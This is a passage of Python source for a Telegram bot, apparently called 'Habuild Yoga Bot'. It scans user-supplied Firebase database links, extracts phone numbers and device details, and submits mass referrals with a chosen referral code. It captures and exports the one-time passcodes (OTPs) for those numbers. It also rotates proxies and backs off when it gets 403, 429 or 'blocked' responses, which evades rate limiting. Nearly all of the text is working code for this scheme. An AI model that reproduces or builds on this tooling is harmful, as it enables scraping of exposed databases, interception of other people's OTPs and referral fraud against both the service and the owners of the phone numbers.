            return (f"🚀 Referral running [{mode}]\n"
                    f"{c['done']}/{c['total']} · ✓ {c['ok']} · ✗ {c['fail']}"
                    f"{extra}\n⏱ {time.time() - t0:.0f}s")

        progress.set(render())

        async def one(item):
            async with sem:
                await wait_gate()
                await asyncio.sleep(random.uniform(dmin, dmax))
                await wait_gate()
                ok, msg, otp = await self._refer_one(item)
                c["done"] += 1
                if ok:
                    c["ok"] += 1
                    c["streak"] = 0
                    item["status"] = "ok"
                    self.state["stats"]["success"] += 1
                    if otp:
                        self.state["otps"].append({"phone": item["phone"], "otp": otp, "ts": time.time()})
                        if len(self.state["otps"]) > 500:
                            self.state["otps"] = self.state["otps"][-500:]
                else:
                    c["fail"] += 1
                    c["streak"] += 1
                    item["status"] = "failed"
                    self.state["stats"]["failed"] += 1
                    low = str(msg).lower()
                    blocked = ("403" in low) or ("contact support" in low) or ("429" in low) or ("blocked" in low)
                    if blocked:
                        engine.POOL.rotate()
                        gate["until"] = max(gate["until"], time.time() + cooldown)
                        c["streak"] = 0
                    elif c["streak"] >= 4:
                        engine.POOL.rotate()
                        gate["until"] = max(gate["until"], time.time() + cooldown * 2)
                        c["streak"] = 0
                progress.set(render())
                if c["done"] % 4 == 0:
                    self.save()

        await asyncio.gather(*[one(it) for it in todo])
        self.save()
        progress.set(f"✅ <b>Referral done</b> ({time.time() - t0:.0f}s)\n"
                     f"✓ {c['ok']} · ✗ {c['fail']} · total {c['total']}")

    async def job_auto(self, progress: Progress):
        live = await self.job_scan(progress)
        if not live:
            return
        await self.job_extract(progress)
        if not self.state["numbers"]:
            return
        await self.job_refer(progress)

    # --------------------------------------------------------------- runner

    async def run_job(self, chat_id: int, name: str, fn):
        if self.job_task and not self.job_task.done():
            await self.tg.send(chat_id, f"⏳ A job is already running: <b>{esc(self.job_name)}</b>.\n"
                                        f"Send ⏹ Stop first.", MAIN_KB)
            return
        self.job_name = name
        progress = Progress(self.tg, chat_id, f"⏳ Starting {esc(name)}…", None)

        async def runner():
            await progress.start()
            stop = asyncio.Event()

            async def ticker():
                while not stop.is_set():
                    await asyncio.sleep(2.5)
                    try:
                        await progress.flush()
                    except Exception:
                        pass

            tk = asyncio.create_task(ticker())
            try:
                await fn(progress)
            except asyncio.CancelledError:
                progress.set("⏹ Stopped.")
                raise
            except Exception as e:
                traceback.print_exc()
                progress.set(f"❌ Error: <code>{esc(str(e)[:200])}</code>")
            finally:
                stop.set()
                tk.cancel()
                try:
                    await progress.flush(force=True)
                except Exception:
                    pass
                self.job_name = ""

        self.job_task = asyncio.create_task(runner())

    async def stop_job(self, chat_id: int):
        if self.job_task and not self.job_task.done():
            self.job_task.cancel()
            await self.tg.send(chat_id, "⏹ Stopping the running job…", MAIN_KB)
        else:
            await self.tg.send(chat_id, "Nothing is running.", MAIN_KB)

    # ------------------------------------------------------------- handlers

    async def on_callback(self, cq):
        await self.tg.call("answerCallbackQuery", callback_query_id=cq["id"])
        chat_id = cq["message"]["chat"]["id"]
        msg_id = cq["message"]["message_id"]
        if chat_id != ADMIN_ID:
            return
        data = cq.get("data", "")

        if data == "menu":
            self.await_mode = None
            await self.tg.edit(chat_id, msg_id, self.home_text(), MAIN_KB)
            return
        if data == "help":
            await self.tg.send(chat_id, HELP_TEXT, MAIN_KB)
            return
        if data == "status":
            await self.tg.send(chat_id, self.status_text(), MAIN_KB)
            return
        if data == "stop":
            await self.stop_job(chat_id)
            return

        if data == "scan":
            await self.run_job(chat_id, "Scan", self.job_scan)
            return
        if data == "extract":
            await self.run_job(chat_id, "Extract", self.job_extract)
            return
        if data == "refer":
            await self.run_job(chat_id, "Referral", self.job_refer)
            return
        if data == "auto":
            await self.run_job(chat_id, "Full Auto", self.job_auto)
            return

        if data == "otps":
            await self.tg.send(chat_id, self.otps_text(), MAIN_KB)
            return
        if data == "export":
            await self.do_export(chat_id)
            return

        if data == "panels":
            await self.tg.edit(chat_id, msg_id, self.panels_text(), PANELS_KB)
            return
        if data == "panels_add":
            self.await_mode = "panels"
            await self.tg.send(chat_id, "Send your Firebase panel links now — one per line (paste text or send a .txt file).",
                               kb([[("🔙 Cancel", "menu")]]))
            return
        if data == "panels_list":
            await self.tg.send(chat_id, self.panels_text(), PANELS_KB)
            return
        if data == "panels_clear":
            self.state["panels"] = []
            self.state["last_scan"] = {"ts": 0, "live": [], "idle": [], "dead": [], "online": 0}
            self.save()
            await self.tg.send(chat_id, "🗑 Panels cleared.", PANELS_KB)
            return

        if data == "proxy_set":
            self.await_mode = "proxies"
            await self.tg.send(chat_id, "Send your proxies now — one per line in any format:\n"
                                        "<code>ip:port</code> · <code>ip:port:user:pass</code> · "
                                        "<code>user:pass@ip:port</code> · <code>http://...</code>\n"
                                        "Rotating endpoint also works, e.g.\n"
                                        "<code>http://user-rotate:pass@p.webshare.io:80/</code>\n"
                                        "Or send a .txt file.",
                               kb([[("🔙 Cancel", "menu")]]))
            return
        if data == "proxy_rm":
            self.state["proxies"] = []
            engine.POOL.set_all([], window=self.state.get("proxy_window", 10))
            self.save()
            await self.tg.send(chat_id, "🗑 Proxies removed — running in direct mode now.", MAIN_KB)
            return
        if data == "proxy_rot":
            active = engine.POOL.rotate()
            if not active:
                await self.tg.send(chat_id, "No proxies set.", MAIN_KB)
                return
            lines = "\n".join(f"• <code>{esc(_mask_proxy(p))}</code>" for p in active)
            await self.tg.send(chat_id, f"🔄 Rotated — active {len(active)} proxies:\n{lines}", MAIN_KB)
            return

        if data == "settings":
            await self.tg.edit(chat_id, msg_id, self.settings_text(), SETTINGS_KB)
            return
        if data == "set_ref":
            self.await_mode = "refcode"
            await self.tg.send(chat_id, "Send the referral code now (just the code).",
                               kb([[("🔙 Cancel", "menu")]]))
            return
        if data == "set_workers":
            self.await_mode = "workers"
            await self.tg.send(chat_id, "Send the number of referral workers, e.g. <code>2</code>.\n"
                                        "Lower = safer. Max 8.", kb([[("🔙 Cancel", "menu")]]))
            return
        if data == "set_speed":
            order = ["safe", "normal", "fast"]
            cur = self.state.get("speed", "safe")
            nxt = order[(order.index(cur) + 1) % len(order)] if cur in order else "safe"
            self.apply_speed(nxt)
            self.save()
            await self.tg.send(chat_id, f"⚡ Speed mode → <b>{nxt}</b>\n{self.speed_line()}", SETTINGS_KB)
            return
        if data == "set_window":
            self.await_mode = "window"
            await self.tg.send(chat_id, "Send how many proxies stay active at once (default <code>10</code>).",
                               kb([[("🔙 Cancel", "menu")]]))
            return
        if data == "set_delay":
            self.await_mode = "delay"
            await self.tg.send(chat_id, "Send delay range in seconds like <code>3-6</code>.\n"
                                        "Between each referral attempt. Higher = safer.",
                               kb([[("🔙 Cancel", "menu")]]))
            return

    def apply_speed(self, name: str):
        preset = SPEEDS.get(name, SPEEDS["safe"])
        self.state["speed"] = name if name in SPEEDS else "safe"
        self.state["workers"] = preset["workers"]
        self.state["delay_min"] = preset["delay_min"]
        self.state["delay_max"] = preset["delay_max"]
        self.state["cooldown"] = preset["cooldown"]

    def speed_line(self) -> str:
        st = self.state
        return (f"workers {st.get('workers')} · delay {st.get('delay_min')}–{st.get('delay_max')}s · "
                f"cooldown {st.get('cooldown')}s")

    def settings_text(self) -> str:
        st = self.state
        return (f"⚙️ <b>Settings</b>\n\n"
                f"🔑 Referral code: <code>{esc(st.get('ref_code') or 'not set')}</code>\n"
                f"👷 Workers: {st.get('workers')}\n"
                f"🐢 Speed mode: {st.get('speed', 'safe')} ({self.speed_line()})\n"
                f"🪟 Proxy window: {st.get('proxy_window')}\n"
                f"⏱ Delay: {st.get('delay_min')}–{st.get('delay_max')}s")

    def panels_text(self) -> str:
        panels = self.state["panels"]
        if not panels:
            return "🔥 <b>Firebase Panels</b>\n\nNo panels yet. Tap ➕ Add Panels and paste your Firebase links."
        lines = [f"🔥 <b>Firebase Panels</b> ({len(panels)})\n"]
        for i, u in enumerate(panels[:30], 1):
            lines.append(f"{i}. <code>{esc(u)}</code>")
        if len(panels) > 30:
            lines.append(f"… +{len(panels) - 30} more")
        return "\n".join(lines)

    def otps_text(self) -> str:
        otps = self.state.get("otps") or []
        if not otps:
            return "🔑 <b>OTPs</b>\n\nNo OTPs captured yet — refer a number first."
        lines = [f"🔑 <b>Last OTPs</b> ({len(otps)})", ""]
        for item in otps[-20:][::-1]:
            ts = time.strftime("%H:%M:%S", time.localtime(item.get("ts", 0)))
            lines.append(f"<code>{esc(item.get('phone'))}</code> → <b>{esc(item.get('otp'))}</b> · {ts}")
        return "\n".join(lines)

    async def do_export(self, chat_id: int):
        st = self.state
        out = []
        out.append("HABUILD YOGA BOT — EXPORT")
        out.append(f"time: {time.strftime('%Y-%m-%d %H:%M:%S')}")
        out.append(f"referral code: {st.get('ref_code') or '(not set)'}")
        out.append(f"panels: {len(st['panels'])}")
        out.append(f"proxies: {len(st['proxies'])}")
        out.append("")
        out.append(f"NUMBERS ({len(st['numbers'])})")
        for n in st["numbers"]:
            out.append(f"{n.get('phone')} | {n.get('status')} | {n.get('panel')} | {n.get('dev')} | {n.get('model')}")
        out.append("")
        out.append(f"OTPS ({len(st.get('otps') or [])})")
        for o in st.get("otps") or []:
            ts = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(o.get("ts", 0)))
            out.append(f"{o.get('phone')} | {o.get('otp')} | {ts}")
        content = "\n".join(out).encode("utf-8")
        fname = f"habuild_export_{time.strftime('%Y%m%d_%H%M%S')}.txt"
        res = await self.tg.send_doc(chat_id, fname, content, caption="📤 Export")
        if not res.get("ok"):
            await self.tg.send(chat_id, "❌ Export failed, try again.", MAIN_KB)

    # ------------------------------------------------------------- messages

    async def on_message(self, message):
        chat_id = message["chat"]["id"]
        if chat_id != ADMIN_ID:
            return
        if message.get("document"):
            await self.handle_document(message)
            return
        text = (message.get("text") or "").strip()
        if not text:
            return

        if text in ("/start", "/menu"):
            self.await_mode = None
            await self.tg.send(chat_id, self.home_text(), MAIN_KB)
            return
        if text == "/help":
            await self.tg.send(chat_id, HELP_TEXT, MAIN_KB)
            return
        if text == "/status":
            await self.tg.send(chat_id, self.status_text(), MAIN_KB)
            return
        if text == "/stop":
            await self.stop_job(chat_id)
            return

        mode = self.await_mode
        self.await_mode = None

        if mode == "refcode":
            code = text.strip().split()[0][:64]
            self.state["ref_code"] = code
            engine.set_refer_code(code)
            self.save()
            await self.tg.send(chat_id, f"✅ Referral code set: <code>{esc(code)}</code>", MAIN_KB)
            return

        if mode == "workers":
            try:
                n = max(1, min(8, int(re.findall(r"\d+", text)[0])))
            except Exception:
                await self.tg.send(chat_id, "Send a number like 2.", MAIN_KB)
                return
            self.state["workers"] = n
            self.save()
            await self.tg.send(chat_id, f"✅ Workers set to <b>{n}</b>.", MAIN_KB)
            return

        if mode == "window":
            try:
                n = max(1, min(200, int(re.findall(r"\d+", text)[0])))
            except Exception:
                await self.tg.send(chat_id, "Send a number like 10.", MAIN_KB)
                return
            self.state["proxy_window"] = n
            engine.POOL.set_window(n)
            self.save()
            await self.tg.send(chat_id, f"✅ Proxy window set to <b>{n}</b>.", MAIN_KB)
            return

        if mode == "delay":
            nums = re.findall(r"\d+(?:\.\d+)?", text)
            if not nums:
                await self.tg.send(chat_id, "Send a range like 3-6.", MAIN_KB)
                return
            if len(nums) == 1:
                lo = hi = float(nums[0])
            else:
                lo, hi = float(nums[0]), float(nums[1])
            lo = max(0.0, lo)
            hi = max(lo, hi)
            self.state["delay_min"], self.state["delay_max"] = lo, hi
            self.save()
            await self.tg.send(chat_id, f"✅ Delay set to <b>{lo}–{hi}s</b>.", MAIN_KB)
            return

        if mode == "proxies":
            proxies = parse_proxy_lines(text)
            if not proxies:
                await self.tg.send(chat_id, "No valid proxy lines found. Format: <code>ip:port</code> or "
                                            "<code>ip:port:user:pass</code> or <code>user:pass@ip:port</code>",
                                   MAIN_KB)
                return
            added = self.add_proxies(proxies)
            await self.tg.send(chat_id, f"✅ Added {added} proxies · total {len(self.state['proxies'])}\n"
                                        f"{self.proxy_line()}", MAIN_KB)
            return

        if mode == "panels":
            panels = parse_panel_lines(text)
            if not panels:
                await self.tg.send(chat_id, "No valid Firebase links found. Paste links like "
                                            "<code>https://xxx.firebaseio.com</code>", MAIN_KB)
                return
            added = self.add_panels(panels)
            await self.tg.send(chat_id, f"✅ Added {added} panels · total {len(self.state['panels'])}", MAIN_KB)
            return

        # no mode → auto-detect
        panels = parse_panel_lines(text)
        proxies = parse_proxy_lines(text)
        did = False
        if panels:
            added = self.add_panels(panels)
            await self.tg.send(chat_id, f"✅ Added {added} panels · total {len(self.state['panels'])}", MAIN_KB)
            did = True
        if proxies:
            added = self.add_proxies(proxies)
            await self.tg.send(chat_id, f"✅ Added {added} proxies · total {len(self.state['proxies'])}\n"
                                        f"{self.proxy_line()}", MAIN_KB)
            did = True
        if not did:
            await self.tg.send(chat_id, "Use the buttons below, or paste Firebase links / proxy lines directly.",
                               MAIN_KB)

    async def handle_document(self, message):
        chat_id = message["chat"]["id"]
        doc = message["document"]
        size = int(doc.get("file_size") or 0)
        if size > 3 * 1024 * 1024:
            await self.tg.send(chat_id, "File too big (max 3 MB).", MAIN_KB)
            return
        file_id = doc["file_id"]
        info = await self.tg.call("getFile", file_id=file_id)
        if not info.get("ok"):
            await self.tg.send(chat_id, "Couldn't download the file, try again.", MAIN_KB)
            return
        file_path = info["result"]["file_path"]
        url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
        try:
            async with self.tg.session.get(url) as r:
                raw = await r.read()
        except Exception:
            await self.tg.send(chat_id, "Couldn't download the file, try again.", MAIN_KB)
            return
        text = raw.decode("utf-8", errors="ignore")
        panels = parse_panel_lines(text)
        proxies = parse_proxy_lines(text)
        msgs = []
        if panels:
            added = self.add_panels(panels)
            msgs.append(f"✅ {added} panels added · total {len(self.state['panels'])}")
        if proxies:
            added = self.add_proxies(proxies)
            msgs.append(f"✅ {added} proxies added · total {len(self.state['proxies'])}")
            msgs.append(self.proxy_line())
        if not msgs:
            msgs.append("Nothing usable found in that file (no Firebase links / proxies).")
        self.await_mode = None
        await self.tg.send(chat_id, "\n".join(msgs), MAIN_KB)

    def load_boot_files(self):
        def _read(path):
            try:
                with open(path, encoding="utf-8", errors="ignore") as f:
                    return f.read()
            except OSError:
                return ""

        px = parse_proxy_lines(_read("proxies.txt"))
        pn = parse_panel_lines(_read("l.txt") + "\n" + _read("panels.txt"))
        n_px = self.add_proxies(px) if px else 0
        n_pn = self.add_panels(pn) if pn else 0
        if n_px or n_pn:
            print(f"boot files: +{n_px} proxies, +{n_pn} panels", flush=True)

    def add_panels(self, urls) -> int:
        added = 0
        for u in urls:
            if u not in self.state["panels"]:
                self.state["panels"].append(u)
                added += 1
        self.save()
        return added

    def add_proxies(self, proxies) -> int:
        added = 0
        for p in proxies:
            if p not in self.state["proxies"]:
                self.state["proxies"].append(p)
                added += 1
        engine.POOL.set_all(self.state["proxies"], window=self.state.get("proxy_window", 10))
        self.save()
        return added

    def proxy_line(self) -> str:
        info = engine.POOL.info()
        extra = " · rotate endpoint (auto IP change)" if info.get("rotating") else ""
        return (f"Proxy pool: {info['total']} total · {info['active']} active "
                f"(window {info['window']}) · {info['bad']} bad{extra}")

    # ---------------------------------------------------------------- loop

    async def dispatch(self, upd):
        try:
            if "callback_query" in upd:
                await self.on_callback(upd["callback_query"])
            elif "message" in upd:
                await self.on_message(upd["message"])
        except Exception:
            traceback.print_exc()

    async def run(self):
        await self.tg.open()
        os.makedirs(DATA_DIR, exist_ok=True)
        self.load()
        self.load_boot_files()
        engine.set_refer_code(self.state.get("ref_code") or "")
        engine.POOL.set_all(self.state.get("proxies") or [], window=self.state.get("proxy_window", 10))
        print("bot started", flush=True)
        offset = 0
        while True:
            try:
                res = await self.tg.call("getUpdates", offset=offset, timeout=25,
                                         allowed_updates=["message", "callback_query"])
                if not res.get("ok"):
                    await asyncio.sleep(3)
                    continue
                for upd in res.get("result", []):
                    offset = max(offset, upd["update_id"] + 1)
                    asyncio.create_task(self.dispatch(upd))
            except asyncio.CancelledError:
                raise
            except Exception:
                traceback.print_exc()
                await asyncio.sleep(3)


def _mask_proxy(p: str) -> str:
    if "@" in p:
        head, tail = p.rsplit("@", 1)
        scheme = ""
        if "://" in head:
            scheme, head = head.split("://", 1)
            scheme += "://"
        user = head.split(":", 1)[0]
        return f"{scheme}{user}:***@{tail}"
    return p


async def main():
    if not TOKEN:
        print("BOT_TOKEN is missing. Put it in .env (BOT_TOKEN=...) or set the env var.")
        return
    engine.FB_CONCURRENCY = 8
    engine.FB_DEVICE_SEM = 20
    engine.FB_PANEL_EXTRACT = 2
    bot = Bot()
    try:
        await bot.run()
    finally:
        await bot.tg.close()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
